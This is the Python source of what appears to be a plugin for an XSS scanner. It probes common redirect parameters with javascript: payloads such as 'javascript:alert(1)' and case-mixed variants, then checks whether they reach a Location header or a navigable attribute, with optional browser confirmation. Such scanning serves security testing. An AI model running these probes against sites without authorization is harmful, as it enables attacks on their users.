"""Open-redirect → javascript: XSS (v3 self-contained plugin)."""

from __future__ import annotations

import hashlib
import re
import time
from typing import List
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from intellixss.http.client import HttpClient
from intellixss.models import InjectionContext, XSSFinding
from intellixss.payloads.generator import make_marker, mark_call

REDIRECT_PARAMS = [
    "redirect",
    "next",
    "return",
    "returnUrl",
    "url",
    "goto",
    "dest",
    "destination",
    "continue",
    "r",
]

PAYLOADS = [
    "javascript:alert(1)",
    "javascript:alert`1`",
    "JaVaScRiPt:alert(1)",
]


def redirect_payloads(marker: str) -> List[str]:
    """``javascript:`` values for *marker*, so a dialog can be attributed to them."""
    return [
        f"javascript:{mark_call(marker)}",
        f"javascript:{mark_call(marker, 'tick')}",
        f"JaVaScRiPt:{mark_call(marker)}",
    ]


def _set_param(url: str, param: str, value: str) -> str:
    p = urlparse(url)
    q = dict(parse_qsl(p.query, keep_blank_values=True))
    q[param] = value
    return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(q), p.fragment))


async def scan_redirect_xss(
    client: HttpClient,
    url: str,
    *,
    browser=None,
    max_payloads: int = 3,
    log=None,
) -> List[XSSFinding]:
    log = log or (lambda *a, **k: None)
    findings: List[XSSFinding] = []

    # One marker per run: every probe below names it, and the browser is asked
    # to prove that marker rather than any dialog the page happens to raise.
    marker = make_marker(hashlib.md5(f"{url}{time.time()}".encode()).hexdigest()[:8])
    payloads = redirect_payloads(marker)

    # Params already in URL + common names
    existing = list(dict(parse_qsl(urlparse(url).query)).keys())
    params = list(dict.fromkeys(existing + REDIRECT_PARAMS))[:12]

    for param in params:
        canary = f"rd{hashlib.md5(f'{param}{time.time()}'.encode()).hexdigest()[:8]}"
        probe = _set_param(url, param, canary)
        st, body, hdrs, fin = await client.request("GET", probe)
        if st == 0:
            continue
        loc = (hdrs or {}).get("Location") or (hdrs or {}).get("location") or ""
        reflected = canary in (body or "") or canary in loc or canary in (fin or "")
        if not reflected:
            continue
        log(f"    [redirect] candidate param={param}", "info")

        for payload in payloads[:max_payloads]:
            attack = _set_param(url, param, payload)
            st2, body2, hdrs2, fin2 = await client.request("GET", attack)
            loc2 = (hdrs2 or {}).get("Location") or (hdrs2 or {}).get("location") or ""
            body2 = body2 or ""
            loc_l, body_l = loc2.lower(), body2.lower()
            marker_l = marker.lower()
            # The old guard was ``"javascript:" in body and payload.split(":")[0]
            # in body`` - but ``payload.split(":")[0]`` is the literal word
            # "javascript", so it reduced to "the page contains javascript:"
            # anywhere, including our own payload echoed as inert text. That is
            # reflection, not a navigable sink. Require instead that *our* marked
            # payload landed somewhere a browser actually navigates:
            #   * the redirect target (Location header), or
            #   * a navigable URL attribute (href/src/action/formaction).
            in_loc = "javascript:" in loc_l and marker_l in loc_l
            in_body = bool(
                re.search(
                    r"""(?:href|src|action|formaction)\s*=\s*["']?\s*javascript:"""
                    r"""[^"'>]*""" + re.escape(marker_l),
                    body_l,
                )
            )
            if not (in_loc or in_body):
                continue

            finding = XSSFinding(
                url=fin2 or attack,
                parameter=param,
                method="GET",
                context=InjectionContext.HTML_ATTR_HREF,
                payload=payload,
                evidence=f"redirect_param reflected; location={loc2[:80]!r}",
                browser_confirmed=False,
                impact="high",
                vulnerability_type="open_redirect_xss",
                confidence=0.75,
            )

            if browser and browser.available:
                # Prefer final URL if body contains clickable js link; else attack URL
                confirm_url = fin2 or attack
                br = await browser.confirm(confirm_url, payload=payload, marker=marker)
                if br.confirmed:
                    finding.browser_confirmed = True
                    finding.confidence = 0.95
                    finding.evidence += f" | browser:{br.detail}"
                elif in_body and payload in body2:
                    # Try synthetic page with the href (same host navigation of attack URL)
                    br2 = await browser.confirm(attack, payload=payload, marker=marker)
                    if br2.confirmed:
                        finding.browser_confirmed = True
                        finding.confidence = 0.95
                        finding.evidence += f" | browser:{br2.detail}"

            findings.append(finding)
            log(
                f"    [VULN] redirect XSS param={param} browser={finding.browser_confirmed}",
                "vuln",
            )
            break
    return findings
